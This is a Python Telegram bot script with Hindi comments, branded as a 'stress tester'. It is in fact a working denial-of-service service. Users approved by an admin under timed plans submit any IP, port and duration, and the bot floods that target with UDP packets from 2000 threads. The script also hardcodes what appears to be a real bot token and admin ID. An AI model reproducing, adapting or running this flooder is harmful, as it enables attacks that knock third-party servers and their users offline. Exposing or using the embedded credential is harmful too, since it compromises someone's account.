CREATOR = "This File Is Made By @ADILBHAI"  # तू अपना नाम लिख दे

import hashlib
import os
import telebot
import logging
import socket
import threading
import time
import random
import json
from datetime import datetime, timedelta
from telebot.types import ReplyKeyboardMarkup, KeyboardButton

# ============================================
# 🔴 तेरा बॉट टोकन और एडमिन ID (यहाँ डाल)
# ============================================
TOKEN = '8596206650:AAGBWbIYrOO7WzGjH9uFD2RXJviHMzKk4tc'
ADMIN_ID = 7740838231
# ============================================

bot = telebot.TeleBot(TOKEN)

# फाइलों के नाम
USERS_FILE = 'users.json'
BLOCKED_PORTS = [8700, 20000, 443, 17500, 9031, 20002, 20001]

# हैश वेरिफिकेशन (क्रिएटर नाम बदलने पर एरर देगा)
Attack = hashlib.sha256(CREATOR.encode()).hexdigest()

# ========== यूजर डेटा हैंडल करने के लिए JSON फंक्शन ==========
def load_users():
    if os.path.exists(USERS_FILE):
        with open(USERS_FILE, 'r') as f:
            return json.load(f)
    return {}

def save_users(users):
    with open(USERS_FILE, 'w') as f:
        json.dump(users, f, indent=4)

def is_admin(user_id):
    return user_id == ADMIN_ID

def is_user_approved(user_id):
    users = load_users()
    user = users.get(str(user_id))
    if not user:
        return False
    if user['plan'] <= 0:
        return False
    if 'valid_until' in user and user['valid_until']:
        valid_date = datetime.strptime(user['valid_until'], '%Y-%m-%d').date()
        if valid_date < datetime.now().date():
            return False
    return True

# ========== असली अटैक इंजन – थ्रेडिंग बेस्ड (कोई बाइनरी नहीं) ==========
class AttackEngine:
    def __init__(self):
        self.running = False
        self.packet_count = 0
        self.lock = threading.Lock()
        self.threads = []

    def flood_worker(self, ip, port):
        """एक वर्कर थ्रेड – UDP पैकेट फोड़ेगा"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        data = random._urandom(1400)  # 1400 bytes (MTU फ्रेंडली)
        while self.running:
            try:
                sock.sendto(data, (ip, port))
                with self.lock:
                    self.packet_count += 1
            except:
                pass
        sock.close()

    def start_attack(self, ip, port, duration, threads=2000):
        """अटैक शुरू करो – थ्रेड्स की फौज खड़ी करो"""
        self.running = True
        self.packet_count = 0
        self.threads = []

        for _ in range(threads):
            t = threading.Thread(target=self.flood_worker, args=(ip, port))
            t.daemon = True
            t.start()
            self.threads.append(t)

        # ड्यूरेशन के लिए सो जाओ
        time.sleep(duration)

        self.running = False
        for t in self.threads:
            t.join(timeout=1)

        return self.packet_count

    def stop_attack(self):
        self.running = False

attack_engine = AttackEngine()

# ========== टेलीग्राम कमांड हैंडलर ==========

@bot.message_handler(commands=['start'])
def send_welcome(message):
    user_id = message.from_user.id
    if not is_admin(user_id) and not is_user_approved(user_id):
        bot.reply_to(message, "*❌ आप अप्रूव्ड नहीं हैं।*", parse_mode='Markdown')
        return

    markup = ReplyKeyboardMarkup(row_width=2, resize_keyboard=True)
    btn1 = KeyboardButton("Attack 🚀")
    btn2 = KeyboardButton("My Account🏦")
    markup.add(btn1, btn2)
    bot.send_message(message.chat.id, "*Choose an option:*", reply_markup=markup, parse_mode='Markdown')

@bot.message_handler(commands=['approve'])
def approve_user(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "*❌ सिर्फ एडमिन अप्रूव कर सकता है।*", parse_mode='Markdown')
        return
    try:
        parts = message.text.split()
        if len(parts) != 4:
            bot.reply_to(message, "*⚠️ सही फॉर्मेट: /approve user_id plan days*", parse_mode='Markdown')
            return
        user_id = parts[1]
        plan = int(parts[2])
        days = int(parts[3])
        valid_until = (datetime.now() + timedelta(days=days)).date().isoformat()
        users = load_users()
        users[user_id] = {'plan': plan, 'valid_until': valid_until}
        save_users(users)
        bot.reply_to(message, f"*✅ User {user_id} approved for {days} days.*", parse_mode='Markdown')
    except Exception as e:
        bot.reply_to(message, f"*❌ Error: {e}*", parse_mode='Markdown')

@bot.message_handler(commands=['disapprove'])
def disapprove_user(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "*❌ सिर्फ एडमिन डिसअप्रूव कर सकता है।*", parse_mode='Markdown')
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            bot.reply_to(message, "*⚠️ सही फॉर्मेट: /disapprove user_id*", parse_mode='Markdown')
            return
        user_id = parts[1]
        users = load_users()
        if user_id in users:
            del users[user_id]
            save_users(users)
            bot.reply_to(message, f"*✅ User {user_id} disapproved.*", parse_mode='Markdown')
        else:
            bot.reply_to(message, "*❌ User not found.*", parse_mode='Markdown')
    except Exception as e:
        bot.reply_to(message, f"*❌ Error: {e}*", parse_mode='Markdown')

@bot.message_handler(func=lambda msg: msg.text == "Attack 🚀")
def attack_button(message):
    if not is_admin(message.from_user.id) and not is_user_approved(message.from_user.id):
        bot.reply_to(message, "*❌ आप अप्रूव्ड नहीं हैं।*", parse_mode='Markdown')
        return
    bot.reply_to(message, "*🔹 Send target IP, port, and time in seconds separated by space.*\nExample: `192.168.1.100 7777 60`", parse_mode='Markdown')
    bot.register_next_step_handler(message, process_attack)

def process_attack(message):
    try:
        args = message.text.split()
        if len(args) != 3:
            bot.reply_to(message, "*❌ Invalid format. Use: IP PORT TIME*", parse_mode='Markdown')
            return
        ip, port, duration = args[0], int(args[1]), int(args[2])
        if port in BLOCKED_PORTS:
            bot.reply_to(message, f"*⚠️ Port {port} is blocked. Use another.*", parse_mode='Markdown')
            return
        if duration > 300:
            bot.reply_to(message, "*⚠️ Max time is 300 seconds.*", parse_mode='Markdown')
            return

        # अटैक शुरू करो – अलग थ्रेड में ताकि बॉट ब्लॉक न हो
        def run():
            bot.send_message(message.chat.id, f"*⚡ Attack started on {ip}:{port} for {duration}s*", parse_mode='Markdown')
            packets = attack_engine.start_attack(ip, port, duration, threads=2000)
            bot.send_message(message.chat.id, f"*✅ Attack finished! Total packets: {packets}*", parse_mode='Markdown')

        threading.Thread(target=run).start()

    except Exception as e:
        bot.reply_to(message, f"*❌ Error: {e}*", parse_mode='Markdown')

@bot.message_handler(func=lambda msg: msg.text == "My Account🏦")
def my_account(message):
    user_id = str(message.from_user.id)
    users = load_users()
    if user_id in users:
        data = users[user_id]
        username = message.from_user.username or "Unknown"
        plan = data.get('plan', 'N/A')
        valid = data.get('valid_until', 'N/A')
        now = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        bot.reply_to(message, f"*USERNAME:* {username}\n*Plan:* {plan}\n*Valid until:* {valid}\n*Current time:* {now}", parse_mode='Markdown')
    else:
        bot.reply_to(message, "*No account info found.*", parse_mode='Markdown')

@bot.message_handler(commands=['status'])
def status_cmd(message):
    if not is_admin(message.from_user.id) and not is_user_approved(message.from_user.id):
        bot.reply_to(message, "*❌ आप अप्रूव्ड नहीं हैं।*", parse_mode='Markdown')
        return
    if attack_engine.running:
        bot.reply_to(message, f"*⚡ Attack is running. Packets sent: {attack_engine.packet_count}*", parse_mode='Markdown')
    else:
        bot.reply_to(message, "*📊 No active attack.*", parse_mode='Markdown')

@bot.message_handler(commands=['stop'])
def stop_cmd(message):
    if not is_admin(message.from_user.id) and not is_user_approved(message.from_user.id):
        bot.reply_to(message, "*❌ आप अप्रूव्ड नहीं हैं।*", parse_mode='Markdown')
        return
    if attack_engine.running:
        attack_engine.stop_attack()
        bot.reply_to(message, "*⏹️ Attack stopped.*", parse_mode='Markdown')
    else:
        bot.reply_to(message, "*❌ No active attack.*", parse_mode='Markdown')

@bot.message_handler(commands=['help'])
def help_cmd(message):
    help_text = """
*🔥 BGMT STRESS TESTER BOT* 🔥
/start – Show main menu
/attack – Start attack (or use button)
/status – Check current attack
/stop – Stop running attack
/help – This help

*Admin only:*
/approve user_id plan days – Approve user
/disapprove user_id – Remove user
    """
    bot.reply_to(message, help_text, parse_mode='Markdown')

# ========== क्रिएटर नाम वेरिफिकेशन ==========
def verify():
    current_hash = hashlib.sha256(CREATOR.encode()).hexdigest()
    if current_hash != Attack:
        raise Exception("Don't Make Any Changes in The Creators Name.")
verify()

# ========== बॉट चलाओ ==========
if __name__ == "__main__":
    print("="*50)
    print("🔥 BGMT Stress Tester Bot (GitHub Ready)")
    print("="*50)
    print(f"✅ Bot Token: {TOKEN[:10]}...")
    print(f"✅ Admin ID: {ADMIN_ID}")
    print("="*50)
    print("\n🚀 Bot is polling... Press Ctrl+C to stop.\n")
    try:
        bot.polling(none_stop=True)
    except KeyboardInterrupt:
        print("\n👋 Bot stopped.")